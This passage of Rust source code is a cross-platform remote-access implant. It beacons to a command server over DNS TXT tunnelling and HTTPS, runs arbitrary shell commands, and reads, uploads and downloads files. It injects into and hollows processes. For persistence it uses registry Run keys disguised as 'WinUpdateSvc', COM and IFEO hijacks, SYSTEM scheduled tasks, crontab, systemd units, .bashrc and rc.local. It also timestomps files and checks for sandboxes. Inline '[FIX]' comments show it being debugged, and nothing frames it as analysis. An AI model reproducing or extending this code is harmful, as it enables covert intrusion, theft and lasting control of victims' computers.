    thread::sleep(Duration::from_millis(jitter(lo, ms + ms / 4)));
}

// ─────────────────────────────────────────────────────────────────── dns ──

fn resolver() -> String {
    if let Ok(txt) = fs::read_to_string("/etc/resolv.conf") {
        for line in txt.lines() {
            if let Some(rest) = line.trim().strip_prefix("nameserver") {
                let ip = rest.trim();
                if !ip.is_empty() && !ip.contains(':') {
                    return format!("{ip}:53");
                }
            }
        }
    }
    const F: [&str; 3] = ["8.8.8.8:53", "1.1.1.1:53", "9.9.9.9:53"];
    F[rand::random::<usize>() % F.len()].to_string()
}

fn build_query(name: &str, id: u16) -> Vec<u8> {
    let mut p = Vec::with_capacity(name.len() + 20);
    p.extend_from_slice(&id.to_be_bytes());
    p.extend_from_slice(&[0x01, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0]);
    for label in name.split('.') {
        p.push(label.len() as u8);
        p.extend_from_slice(label.as_bytes());
    }
    p.push(0);
    p.extend_from_slice(&[0x00, 0x10, 0x00, 0x01]);
    p
}

fn skip_name(buf: &[u8], mut pos: usize) -> Option<usize> {
    loop {
        let b = *buf.get(pos)?;
        if b & 0xC0 == 0xC0 {
            return Some(pos + 2);
        }
        if b == 0 {
            return Some(pos + 1);
        }
        pos += 1 + b as usize;
    }
}

fn parse_txt(buf: &[u8]) -> Option<Vec<u8>> {
    if buf.len() < 12 {
        return None;
    }
    let an = u16::from_be_bytes([buf[6], buf[7]]) as usize;
    let mut pos = skip_name(buf, 12)?;
    pos = pos.checked_add(4)?;
    let mut out = Vec::new();
    for _ in 0..an {
        pos = skip_name(buf, pos)?;
        if pos + 10 > buf.len() {
            return None;
        }
        let rtype = u16::from_be_bytes([buf[pos], buf[pos + 1]]);
        let rdlen = u16::from_be_bytes([buf[pos + 8], buf[pos + 9]]) as usize;
        pos += 10;
        let end = pos.checked_add(rdlen)?;
        if end > buf.len() {
            return None;
        }
        if rtype == 16 {
            let mut p = pos;
            while p < end {
                let l = buf[p] as usize;
                p += 1;
                if p + l > end {
                    break;
                }
                out.extend_from_slice(&buf[p..p + l]);
                p += l;
            }
        }
        pos = end;
    }
    Some(out)
}

// [FIX 7] one query, one reply slice
fn dns_query(sock: &UdpSocket, target: &str, name: &str) -> Option<Vec<u8>> {
    let id = rand::random::<u16>();
    sock.send_to(&build_query(name, id), target).ok()?;
    let mut buf = [0u8; 1500];
    let (n, _) = sock.recv_from(&mut buf).ok()?;
    if n < 12 || u16::from_be_bytes([buf[0], buf[1]]) != id || buf[2] & 0x80 == 0 {
        return None;
    }
    if buf[3] & 0x0F != 0 {
        return None;
    }
    parse_txt(&buf[..n])
}

fn dns_exchange(
    z: &str, agent: &str, seq: u32, kind: &str, data: &[u8], last: &mut u32,
) -> Option<(String, Vec<u8>)> {
    let wire = hex::encode(&seal(agent, seq, kind, data)?);
    let labels: Vec<&str> = wire
        .as_bytes()
        .chunks(DNS_CHUNK * 2)
        .map(|c| std::str::from_utf8(c).unwrap_or(""))
        .collect();

    let budget = DNS_NAME_MAX.saturating_sub(agent.len() + z.len() + 2);
    let mut groups: Vec<Vec<&str>> = Vec::new();
    let mut cur: Vec<&str> = Vec::new();
    let mut used = 0usize;
    for l in labels {
        if !cur.is_empty() && used + l.len() + 1 > budget {
            groups.push(std::mem::take(&mut cur));
            used = 0;
        }
        cur.push(l);
        used += l.len() + 1;
    }
    if !cur.is_empty() {
        groups.push(cur);
    }

    let sock = UdpSocket::bind("0.0.0.0:0").ok()?;
    sock.set_read_timeout(Some(Duration::from_secs(jitter(3, 7)))).ok()?;
    let target = resolver();

    let mut acc = String::new();
    for g in groups {
        let name = format!("{}.{}.{}", g.join("."), agent, z);
        acc.push_str(std::str::from_utf8(&dns_query(&sock, &target, &name)?).ok()?);
    }

    // [FIX 7] drain the reply. A single-query frame decodes here and costs nothing.
    let poll_name = format!("{}.{}.{}", DNS_POLL, agent, z);
    let mut polls = 0usize;
    loop {
        if let Some(frame) = hex::decode(acc.trim()).ok() {
            if let Some((rs, rk, p)) = open(agent, &frame) {
                return if rs <= *last {
                    None
                } else {
                    *last = rs;
                    Some((rk, p))
                };
            }
        }
        if polls >= DNS_POLL_MAX {
            return None;
        }
        polls += 1;
        let mut part = dns_query(&sock, &target, &poll_name)?;
        if part.is_empty() {
            part = dns_query(&sock, &target, &poll_name)?; // one tolerance retry
            if part.is_empty() {
                return None;
            }
        }
        acc.push_str(std::str::from_utf8(&part).ok()?);
    }
}

// ─────────────────────────────────────────────────────────────────── tls ──

fn tls_connect(host: &str, port: u16, to: Duration) -> Option<native_tls::TlsStream<TcpStream>> {
    let sock = TcpStream::connect((host, port)).ok()?;
    sock.set_read_timeout(Some(to)).ok()?;
    sock.set_write_timeout(Some(to)).ok()?;
    let _ = sock.set_nodelay(true);
    let cx = native_tls::TlsConnector::builder().build().ok()?;
    cx.connect(host, sock).ok()
}

fn read_line<R: Read>(r: &mut R) -> Option<String> {
    let mut b = Vec::new();
    let mut one = [0u8; 1];
    while b.len() < 1024 {
        if r.read(&mut one).ok()? == 0 {
            return None;
        }
        if one[0] == b'\n' {
            break;
        }
        b.push(one[0]);
    }
    Some(String::from_utf8_lossy(&b).trim_end_matches('\r').to_string())
}

fn read_head<R: Read>(r: &mut R) -> Option<Vec<u8>> {
    let mut b = Vec::new();
    let mut one = [0u8; 1];
    while b.len() < 8192 {
        if r.read(&mut one).ok()? == 0 {
            return None;
        }
        b.push(one[0]);
        if b.ends_with(b"\r\n\r\n") {
            return Some(b);
        }
    }
    None
}

fn header_value<'a>(head: &'a str, key: &str) -> Option<&'a str> {
    head.lines()
        .find_map(|l| l.strip_prefix(key).map(|v| v.trim_start_matches(':')))
        .map(str::trim)
}

fn read_chunked<R: Read>(r: &mut R) -> Option<Vec<u8>> {
    let mut out = Vec::new();
    loop {
        let line = read_line(r)?;
        let size = usize::from_str_radix(line.split(';').next()?.trim(), 16).ok()?;
        if size == 0 {
            return Some(out);
        }
        let mut chunk = vec![0u8; size];
        r.read_exact(&mut chunk).ok()?;
        out.extend_from_slice(&chunk);
        read_line(r)?;
        if out.len() > MAX_BODY {
            return None;
        }
    }
}

fn https_exchange(
    z: &str, agent: &str, seq: u32, kind: &str, data: &[u8], last: &mut u32,
) -> Option<(String, Vec<u8>)> {
    let mut s = tls_connect(z, cfg().port, Duration::from_secs(jitter(6, 15)))?; // [FIX 1]
    let frame = seal(agent, seq, kind, data)?;

    let head = format!(
        "POST /api/v1/{kind} HTTP/1.1\r\nHost: {z}\r\nUser-Agent: {}\r\n\
         Content-Type: application/octet-stream\r\nContent-Length: {}\r\n\
         X-Request-Id: {agent}\r\nConnection: close\r\n\r\n",
        frame.len(),
        cfg().ua // [FIX 1]
    );
    s.write_all(head.as_bytes()).ok()?;
    s.write_all(&frame).ok()?;
    s.flush().ok()?;

    let hdr = String::from_utf8_lossy(&read_head(&mut s)?).to_ascii_lowercase();
    if !hdr.starts_with("http/1.1 200") && !hdr.starts_with("http/1.0 200") {
        return None;
    }

    let body = if hdr.contains("transfer-encoding: chunked") {
        read_chunked(&mut s)?
    } else {
        let len = header_value(&hdr, "content-length")?.parse::<usize>().ok()?;
        if len == 0 || len > MAX_BODY {
            return None;
        }
        let mut b = vec![0u8; len];
        s.read_exact(&mut b).ok()?;
        b
    };

    let (rs, rk, p) = open(agent, &body)?;
    if rs <= *last {
        return None;
    }
    *last = rs;
    Some((rk, p))
}

// ───────────────────────────────────────────────────────────── transport ──

#[derive(Clone, Copy)]
enum Transport {
    Dns,
    Tls,
    Both,
}

fn exchange(
    z: &str, a: &str, t: Transport, seq: u32, kind: &str, data: &[u8], last: &mut [u32; 3],
) -> Option<(String, Vec<u8>)> {
    match t {
        Transport::Dns => dns_exchange(z, a, seq, kind, data, &mut last[0]),
        Transport::Tls => https_exchange(z, a, seq, kind, data, &mut last[1]),
        Transport::Both => match https_exchange(z, a, seq, kind, data, &mut last[1]) {
            Some(v) => Some(v),
            None => dns_exchange(z, a, seq, kind, data, &mut last[0]),
        },
    }
}

// ───────────────────────────────────────────────────────────────── process ──

#[cfg_attr(not(windows), allow(unused_mut))]
fn run(prog: &str, args: &[&str]) -> Option<std::process::Output> {
    let mut c = Command::new(prog);
    c.args(args).stdin(Stdio::null());
    #[cfg(windows)]
    {
        c.creation_flags(CREATE_NO_WINDOW);
    }
    c.output().ok()
}

fn shell(line: &str) -> (bool, String) {
    #[cfg(windows)]
    let out = run("cmd", &["/C", line]);
    #[cfg(not(windows))]
    let out = run("sh", &["-c", line]);

    match out {
        Some(o) => {
            let mut s = String::from_utf8_lossy(&o.stdout).into_owned();
            let e = String::from_utf8_lossy(&o.stderr);
            if !e.trim().is_empty() {
                s.push_str("\n[stderr] ");
                s.push_str(&e);
            }
            (o.status.success(), s)
        }
        None => (false, "spawn failed".to_string()),
    }
}

fn ls(path: &str) -> (bool, String) {
    let target = if path.is_empty() { "." } else { path };
    match fs::read_dir(target) {
        Ok(rd) => {
            let mut out = String::new();
            for e in rd.flatten() {
                let md = e.metadata();
                let dir = md.as_ref().map(|m| m.is_dir()).unwrap_or(false);
                let size = md.as_ref().map(|m| m.len()).unwrap_or(0);
                out.push_str(&format!(
                    "{}{:>12}  {}\n",
                    if dir { 'd' } else { '-' },
                    size,
                    e.file_name().to_string_lossy()
                ));
            }
            (true, out)
        }
        Err(e) => (false, e.to_string()),
    }
}

fn cat(path: &str) -> (bool, String) {
    match fs::read(path) {
        Ok(d) => {
            let cut = d.len().min(MAX_BODY);
            (true, String::from_utf8_lossy(&d[..cut]).into_owned())
        }
        Err(e) => (false, e.to_string()),
    }
}

#[cfg(windows)]
fn ps() -> (bool, String) {
    #[repr(C)]
    struct Entry {
        size: u32,
        usage: u32,
        pid: u32,
        heap: usize,
        module: u32,
        threads: u32,
        ppid: u32,
        prio: i32,
        flags: u32,
        name: [u16; 260],
    }
    unsafe {
        let h = win::CreateToolhelp32Snapshot(0x2, 0);
        if h as isize == -1 {
            return (false, "snapshot failed".to_string());
        }
        let mut e: Entry = std::mem::zeroed();
        e.size = std::mem::size_of::<Entry>() as u32;
        let mut out = String::new();
        if win::Process32FirstW(h, &mut e as *mut Entry as *mut c_void) != 0 {
            loop {
                let name = String::from_utf16_lossy(&e.name);
                out.push_str(&format!("{}\t{}\n", e.pid, name.trim_end_matches('\0')));
                e.size = std::mem::size_of::<Entry>() as u32;
                if win::Process32NextW(h, &mut e as *mut Entry as *mut c_void) == 0 {
                    break;
                }
            }
        }
        win::CloseHandle(h);
        (true, out)
    }
}

#[cfg(not(windows))]
fn ps() -> (bool, String) {
    let mut out = String::new();
    if let Ok(rd) = fs::read_dir("/proc") {
        for e in rd.flatten() {
            let pid = e.file_name().to_string_lossy().to_string();
            if !pid.chars().all(|c| c.is_ascii_digit()) {
                continue;
            }
            if let Ok(cmd) = fs::read_to_string(e.path().join("comm")) {
                out.push_str(&format!("{}\t{}\n", pid, cmd.trim()));
            }
        }
    }
    (true, out)
}

fn who() -> String {
    env::var("USERNAME")
        .or_else(|_| env::var("USER"))
        .unwrap_or_else(|_| "?".to_string())
}

fn host() -> String {
    env::var("COMPUTERNAME")
        .or_else(|_| env::var("HOSTNAME"))
        .or_else(|_| fs::read_to_string("/etc/hostname").map(|s| s.trim().to_string()))
        .unwrap_or_else(|_| "?".to_string())
}

fn sysinfo(agent: &str) -> (bool, String) {
    let mut s = String::new();
    s.push_str(&format!("agent  {agent}\n"));
    s.push_str(&format!("exe    {}\n", self_path().display()));
    s.push_str(&format!(
        "cwd    {}\n",
        env::current_dir().map(|p| p.display().to_string()).unwrap_or_default()
    ));
    s.push_str(&format!("os     {} {}\n", env::consts::OS, env::consts::ARCH));
    s.push_str(&format!("user   {}\n", who()));
    s.push_str(&format!("host   {}\n", host()));
    s.push_str(&format!("admin  {}\n", is_admin()));
    s.push_str(&format!("dbg    {}\n", dbg()));
    s.push_str(&format!("pid    {}\n", std::process::id()));
    #[cfg(windows)]
    s.push_str(&format!("uptime {}s\n", win::GetTickCount64() / 1000));
    (true, s)
}

fn download(path: &str, off: u64, len: usize) -> (bool, String) {
    match fs::read(path) {
        Ok(d) => {
            let start = (off as usize).min(d.len());
            let end = start.saturating_add(len.min(CHUNK)).min(d.len());
            (true, format!("{}/{}\n{}", start, d.len(), hex::encode(&d[start..end])))
        }
        Err(e) => (false, e.to_string()),
    }
}

fn upload(path: &str, off: u64, hex_data: &str) -> (bool, String) {
    let data = match hex::decode(hex_data) {
        Ok(d) => d,
        Err(e) => return (false, e.to_string()),
    };
    let mut f = match OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(off == 0)
        .open(path)
    {
        Ok(f) => f,
        Err(e) => return (false, e.to_string()),
    };
    if off != 0 {
        if let Err(e) = f.seek(SeekFrom::Start(off)) {
            return (false, e.to_string());
        }
    }
    match f.write_all(&data) {
        Ok(_) => (true, format!("{} bytes at {}", data.len(), off)),
        Err(e) => (false, e.to_string()),
    }
}

fn kill(pid: u32) -> (bool, String) {
    #[cfg(windows)]
    let out = run("taskkill", &["/F", "/PID", &pid.to_string()]);
    #[cfg(not(windows))]
    let out = run("kill", &["-9", &pid.to_string()]);
    match out {
        Some(o) => (o.status.success(), String::from_utf8_lossy(&o.stdout).into_owned()),
        None => (false, "spawn failed".to_string()),
    }
}

// ─────────────────────────────────────────────────────────── persistence ──

fn self_path() -> PathBuf {
    if let Some(p) = MOD_PATH.get() {
        return p.clone();
    }
    env::current_exe().unwrap_or_else(|_| PathBuf::from("."))
}

fn is_dll() -> bool {
    self_path()
        .extension()
        .map(|e| e.eq_ignore_ascii_case("dll"))
        .unwrap_or(false)
}

#[cfg(windows)]
fn resolve_module_path() {
    let h = HINST.load(Ordering::SeqCst) as *mut c_void;
    if h.is_null() {
        return;
    }
    let mut buf = vec![0u16; 1024];
    let n = unsafe { win::GetModuleFileNameW(h, buf.as_mut_ptr(), buf.len() as u32) } as usize;
    if n == 0 || n >= buf.len() {
        return;
    }
    let p = PathBuf::from(String::from_utf16_lossy(&buf[..n]));
    if p.is_file() {
        MOD_PATH.set(p).ok();
    }
}

#[cfg(not(windows))]
fn resolve_module_path() {}

fn drop_dir() -> PathBuf {
    #[cfg(windows)]
    {
        if let Some(a) = env::var_os("APPDATA") {
            return Path::new(&a).join(r"Microsoft\Windows\Cache");
        }
        if let Some(t) = env::var_os("TEMP") {
            return PathBuf::from(t);
        }
    }
    if let Some(h) = env::var_os("HOME") {
        return Path::new(&h).join(".local/share/.cache");
    }
    env::temp_dir()
}

fn install() -> Option<PathBuf> {
    let dir = drop_dir();
    fs::create_dir_all(&dir).ok()?;
    let stem = format!(
        "{}_{}",
        cfg().drops[rand::random::<usize>() % cfg().drops.len()],
        rand_str(8)
    );
    #[cfg(windows)]
    let dst = dir.join(format!("{stem}{}", if is_dll() { ".dll" } else { ".exe" })); // [FIX 3]
    #[cfg(not(windows))]
    let dst = dir.join(stem);

    if dst == self_path() {
        return Some(dst);
    }
    fs::copy(self_path(), &dst).ok()?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(&dst, fs::Permissions::from_mode(0o755));
    }
    Some(dst)
}

#[cfg(windows)]
fn reg_set(key: &str, name: Option<&str>, val: &str) {
    let mut a: Vec<&str> = vec!["add", key];
    match name {
        Some(n) => {
            a.push("/v");
            a.push(n);
        }
        None => a.push("/ve"),
    }
    a.extend_from_slice(&["/t", "REG_SZ", "/d", val, "/f"]);
    let _ = run("reg", &a);
}

// [FIX 3] dll stage launches through rundll32, exe stage directly
#[cfg(windows)]
fn launch_cmd(p: &Path) -> String {
    if p.extension().map(|e| e.eq_ignore_ascii_case("dll")).unwrap_or(false) {
        format!("rundll32.exe \"{}\",Run {}", p.display(), cfg().marker)
    } else {
        format!("\"{}\" {}", p.display(), cfg().marker)
    }
}

#[cfg(windows)]
fn spawn_detached(p: &Path, prev: Option<&Path>) {
    let mut c = if p.extension().map(|e| e.eq_ignore_ascii_case("dll")).unwrap_or(false) {
        let mut c = Command::new("rundll32");
        c.arg(format!("{},Run", p.display()));
        c
    } else {
        let mut c = Command::new(p);
        c
    };
    c.arg(cfg().marker);
    if let Some(pr) = prev {
        c.arg(pr);
    }
    let _ = c.spawn();
}

#[cfg(not(windows))]
fn spawn_detached(p: &Path, prev: Option<&Path>) {
    let mut c = Command::new("setsid");
    c.arg("-f").arg(p).arg(cfg().marker);
    if let Some(pr) = prev {
        c.arg(pr);
    }
    if c.spawn().is_err() {
        let mut line = format!("nohup '{}' {}", p.display(), cfg().marker);
        if let Some(pr) = prev {
            line.push_str(&format!(" '{}'", pr.display()));
        }
        line.push_str(" >/dev/null 2>&1 &");
        let _ = Command::new("sh").args(["-c", &line]).spawn();
    }
}

#[cfg(windows)]
fn persist(p: &Path) {
    let path = p.display().to_string();
    let launch = launch_cmd(p);

    reg_set(RUN_KEY, Some("WinUpdateSvc"), &launch);

    if let Some(appdata) = env::var_os("APPDATA") {
        let lnk = Path::new(&appdata)
            .join(r"Microsoft\Windows\Start Menu\Programs\Startup\WinUpdateSvc.lnk");
        let (target, args) = if is_dll() {
            ("rundll32.exe".to_string(), format!("\"{}\",Run {}", path, cfg().marker))
        } else {
            (path.clone(), cfg().marker)
        };
        let ps = format!(
            "$s=(New-Object -ComObject WScript.Shell).CreateShortcut('{}');\
             $s.TargetPath='{}';$s.Arguments='{}';$s.WindowStyle=7;$s.Save()",
            lnk.display(),
            target,
            args
        );
        let _ = run("powershell", &["-NoP", "-NonI", "-C", &ps]);
    }

    let dll = p.with_extension("dll");
    if dll.is_file() {
        let d = dll.display().to_string();
        reg_set(COM_CLSID, None, &d);
        reg_set(COM_CLSID, Some("ThreadingModel"), "Both");
    }

    let admin = is_admin();
    let mut task: Vec<&str> = vec![
        "/create", "/tn", TASK_USER, "/tr", &launch, "/sc", "onlogon", "/f",
    ];
    if admin {
        task.extend_from_slice(&["/rl", "highest"]);
    }
    let _ = run("schtasks", &task);

    if admin {
        reg_set(IFEO_KEY, Some("Debugger"), &path);
        let _ = run(
            "schtasks",
            &[
                "/create", "/tn", TASK_SYS, "/tr", &launch, "/sc", "onstart", "/ru", "SYSTEM",
                "/rl", "highest", "/f",
            ],
        );
    }
}

#[cfg(not(windows))]
fn persist(p: &Path) {
    let path = p.display().to_string();
    let _ = run(
        "sh",
        &["-c", &format!("(crontab -l 2>/dev/null; echo '@reboot {path} {}') | crontab -", cfg().marker)],
    );

    if let Some(home) = env::var_os("HOME") {
        let unit_dir = Path::new(&home).join(".config/systemd/user");
        if fs::create_dir_all(&unit_dir).is_ok() {
            let unit = format!(
                "[Unit]\nDescription=User Service\n\n[Service]\nExecStart={path} {}\n\
                 Restart=always\nRestartSec=30\n\n[Install]\nWantedBy=default.target\n",
                cfg().marker
            );
            if fs::write(unit_dir.join("uservice.service"), unit).is_ok() {
                let _ = run("systemctl", &["--user", "enable", "--now", "uservice.service"]);
            }
        }
        if let Ok(mut f) = OpenOptions::new()
            .append(true)
            .create(true)
            .open(Path::new(&home).join(".bashrc"))
        {
            let _ = writeln!(f, "(pgrep -f '{path}' >/dev/null || {path} {} &)", cfg().marker);
        }
    }
    if let Ok(mut f) = OpenOptions::new().append(true).open("/etc/rc.local") {
        let _ = writeln!(f, "{path} {} &", cfg().marker);
    }
}

#[cfg(windows)]
fn remove_path(p: &Path) {
    use std::os::windows::ffi::OsStrExt;
    let mut w: Vec<u16> = p.as_os_str().encode_wide().collect();
    w.push(0);
    unsafe {
        win::MoveFileExW(w.as_ptr(), std::ptr::null(), 0x4);
    }
}

#[cfg(not(windows))]
fn remove_path(p: &Path) {
    let _ = fs::remove_file(p);
}

fn uninstall() -> ! {
    let me = self_path();
    #[cfg(windows)]
    {
        let _ = run("reg", &["delete", RUN_KEY, "/v", "WinUpdateSvc", "/f"]);
        let _ = run("reg", &["delete", IFEO_KEY, "/v", "Debugger", "/f"]);
        let _ = run("reg", &["delete", COM_CLSID, "/f"]);
        let _ = run("schtasks", &["/delete", "/tn", TASK_USER, "/f"]);
        let _ = run("schtasks", &["/delete", "/tn", TASK_SYS, "/f"]);
        if let Some(appdata) = env::var_os("APPDATA") {
            let _ = fs::remove_file(
                Path::new(&appdata)
                    .join(r"Microsoft\Windows\Start Menu\Programs\Startup\WinUpdateSvc.lnk"),
            );
        }
        let _ = run(
            "cmd",
            &["/C", &format!("timeout /t 2 >nul & del /f /q \"{}\"", me.display())],
        );
    }
    #[cfg(not(windows))]
    {
        let p = me.display().to_string();
        let _ = run(
            "sh",
            &["-c", &format!("crontab -l 2>/dev/null | grep -v '{p}' | crontab -")],
        );
        let _ = run("sh", &["-c", &format!("rm -f '{p}'")]);
    }
    remove_path(&me);
    std::process::exit(0);
}

#[cfg(windows)]
fn timestomp(p: &Path) {
    use std::os::windows::ffi::OsStrExt;
    let mut w: Vec<u16> = p.as_os_str().encode_wide().collect();
    w.push(0);
    unsafe {
        let h = win::CreateFileW(
            w.as_ptr(), 0x100, 0, std::ptr::null_mut(), 3, 0x0200_0000,
            std::ptr::null_mut(),
        );
        if h as isize == -1 {
            return;
        }
        let t: u64 = 133_620_000_000_000_000;
        let ft = win::FileTime { lo: t as u32, hi: (t >> 32) as u32 };
        win::SetFileTime(h, std::ptr::null(), &ft, &ft);
        win::CloseHandle(h);
    }
}

#[cfg(not(windows))]
fn timestomp(_p: &Path) {}

// ──────────────────────────────────────────────────────────────────── loop ──

fn report(z: &str, a: &str, t: Transport, seq: u32, last: &mut [u32; 3], ok: bool, body: &str) {
    let mut b = String::with_capacity(body.len() + 2);
    b.push(if ok { '1' } else { '0' });
    b.push('\n');
    b.push_str(body);
    if b.len() > MAX_BODY {
        let mut n = MAX_BODY;
        while !b.is_char_boundary(n) {
            n -= 1;
        }
        b.truncate(n);
    }
    let _ = exchange(z, a, t, seq, "res", b.as_bytes(), last);
}

fn reap(prev: Option<PathBuf>) {
    let Some(prev) = prev else { return };
    sleep_j(60_000);
    if prev != self_path() {
        let _ = fs::remove_file(prev);
    }
}

fn regen_cycle() {
    sleep_j(jitter(300_000, 900_000));
    if let Some(next) = regenerate() {
        persist(&next);
        let cur = self_path();
        spawn_detached(&next, Some(&cur));
        std::process::exit(0);
    }
}

// [FIX 5] right-anchored tail split so paths with spaces survive
fn split_tail(s: &str, n: usize) -> Option<(String, Vec<&str>)> {
    let mut parts: Vec<&str> = s.rsplitn(n + 1, ' ').collect();
    if parts.len() < n + 1 {
        return None;
    }
    parts.reverse();
    let tail = parts.split_off(parts.len() - n);
    Some((parts.join(" "), tail))
}

fn dispatch(agent: &str, line: &str) -> (bool, String, Option<u64>) {
    let (op, rest) = match line.split_once(' ') {
        Some((a, b)) => (a, b.trim()),
        None => (line, ""),
    };
    match op {
        "pwd" => (
            true,
            env::current_dir().map(|p| p.display().to_string()).unwrap_or_default(),
            None,
        ),
        "cd" => match env::set_current_dir(rest) {
            Ok(_) => (true, String::new(), None),
            Err(e) => (false, e.to_string(), None),
        },
        "ls" => {
            let (o, b) = ls(rest);
            (o, b, None)
        }
        "cat" => {
            let (o, b) = cat(rest);
            (o, b, None)
        }
        "ps" => {
            let (o, b) = ps();
            (o, b, None)
        }
        "sysinfo" => {
            let (o, b) = sysinfo(agent);
            (o, b, None)
        }
        "download" => {
            let (path, t) = match split_tail(rest, 2) {
                Some(v) => v,
                None => (rest.to_string(), Vec::new()),
            };
            let off = t.first().and_then(|v| v.parse().ok()).unwrap_or(0u64);
            let len = t.get(1).and_then(|v| v.parse().ok()).unwrap_or(CHUNK);
            let (o, b) = download(&path, off, len);
            (o, b, None)
        }
        "upload" => {
            let (head, t) = match split_tail(rest, 1) {
                Some(v) => v,
                None => (rest.to_string(), Vec::new()),
            };
            let hexdata = t.first().copied().unwrap_or("");
            let (path, off) = match head.rsplit_once(' ') {
                Some((p, o)) if o.parse::<u64>().is_ok() => {
                    (p.to_string(), o.parse::<u64>().unwrap())
                }
                _ => (head, 0u64),
            };
            let (o, b) = upload(&path, off, hexdata);
            (o, b, None)
        }
        "kill" => {
            let pid = rest.parse::<u32>().unwrap_or(0);
            if pid == 0 {
                (false, "bad pid".to_string(), None)
            } else {
                let (o, b) = kill(pid);
                (o, b, None)
            }
        }
        "persist" => {
            persist(&self_path());
            (true, String::new(), None)
        }
        "reinstall" => match install() {
            Some(d) => {
                persist(&d);
                spawn_detached(&d, None);
                (true, d.display().to_string(), None)
            }
            None => (false, "install failed".to_string(), None),
        },
        "regen" => match regenerate() {
            Some(d) => {
                persist(&d);
                let cur = self_path();
                spawn_detached(&d, Some(&cur));
                (true, d.display().to_string(), None)
            }
            None => (false, "regen failed".to_string(), None),
        },
        "inject" => {
            let mut it = rest.split_whitespace();
            let pid = it.next().and_then(|v| v.parse::<u32>().ok()).unwrap_or(0);
            let dll = match it.next() {
                Some(p) => PathBuf::from(p),
                None => self_path().with_extension("dll"),
            };
            if pid == 0 {
                (false, "usage: inject <pid> [dll]".to_string(), None)
            } else if !dll.is_file() {
                (false, format!("missing {}", dll.display()), None)
            } else if inject(pid, &dll) {
                (true, format!("injected into {pid}"), None)
            } else {
                (false, "inject failed".to_string(), None)
            }
        }
        "hollow" => {
            #[cfg(windows)]
            {
                let target = if rest.is_empty() { HOLLOW_DEFAULT } else { rest };
                match hollow(target) {
                    Ok(m) => (true, m, None),
                    Err(e) => (false, format!("hollow: {e}"), None),
                }
            }
            #[cfg(not(windows))]
            {
                (false, "hollow is windows-only".to_string(), None)
            }
        }
        "sleep" => {
            let n = rest.parse::<u64>().unwrap_or(60);
            (true, String::new(), Some(n))
        }
        "killbeacon" => (true, "bye".to_string(), Some(u64::MAX)),
        "uninstall" => uninstall(),
        _ => {
            let (o, b) = shell(line);
            (o, b, None)
        }
    }
}

fn run_loop(regen: bool) -> ! {
    let z = zone();
    let agent = format!("{:x}{}", std::process::id() & 0xffff, rand_str(6));
    let mut seq = 0u32;
    let mut last = [0u32; 3];

    if regen {
        thread::spawn(regen_cycle);
    }

    let mut t = Transport::Both;
    seq += 1;
    if let Some((_, r)) = exchange(&z, &agent, Transport::Both, seq, "reg", b"", &mut last) {
        t = match String::from_utf8_lossy(&r).trim() {
            "dns" => Transport::Dns,
            "tls" => Transport::Tls,
            _ => Transport::Both,
        };
    }

    let base = cfg().sleep; // [FIX 1]
    let mut nap = if base > 0 { jitter(base, base + base / 2) } else { jitter(30, 60) };
    let mut active = 0u32;

    loop {
        let mut out: Option<(bool, String)> = None;

        seq += 1;
        if let Some((kind, p)) = exchange(&z, &agent, t, seq, "cmd", b"", &mut last) {
            if kind == "cmd" {
                // [FIX 6] keep a lone space (turbo keepalive), strip only newlines
                let line = String::from_utf8_lossy(&p)
                    .trim_end_matches(&['\r', '\n'][..])
                    .to_string();
                if !line.is_empty() {
                    let (ok, body, ctl) = dispatch(&agent, &line);
                    match ctl {
                        Some(u64::MAX) => {
                            seq += 1;
                            report(&z, &agent, t, seq, &mut last, true, &body);
                            std::process::exit(0);
                        }
                        Some(n) => nap = n.max(5),
                        None => out = Some((ok, body)),
                    }
                    active = 6;
                }
            }
        }

        if let Some((ok, body)) = out {
            seq += 1;
            report(&z, &agent, t, seq, &mut last, ok, body);
        }

        let wait = if active > 0 {
            active -= 1;
            jitter(2, 5)
        } else {
            nap + jitter(0, nap / 2)
        };
        sleep_j(wait * 1000);
    }
}

pub fn entry() {
    init_api();
    load_cfg(); // [FIX 1] before any marker comparison

    let argv: Vec<String> = env::args().collect();
    let marker = cfg().marker.clone();
    if let Some(i) = argv.iter().position(|a| a == &marker) {
        let prev = argv.get(i + 1).map(PathBuf::from);
        load_material();
        unsafe { blind() };
        thread::spawn(move || reap(prev));
        run_loop(true);
    }

    if sandbox() {
        return;
    }
    sleep_j(jitter(3_000, 25_000));

    match install() {
        Some(dst) => {
            persist(&dst);
            spawn_detached(&dst, None);
            sleep_j(jitter(20_000, 40_000));
        }
        None => {
            load_material();
            unsafe { blind() };
            run_loop(true);
        }
    }
}

pub fn dll_entry() {
    if STARTED.swap(true, Ordering::SeqCst) { // [FIX 8] one loop per process
        return;
    }
    sleep_j(800);
    init_api();
    resolve_module_path(); // [FIX 3]
    load_cfg();
    load_material();
    unsafe { blind() };
    run_loop(false);
}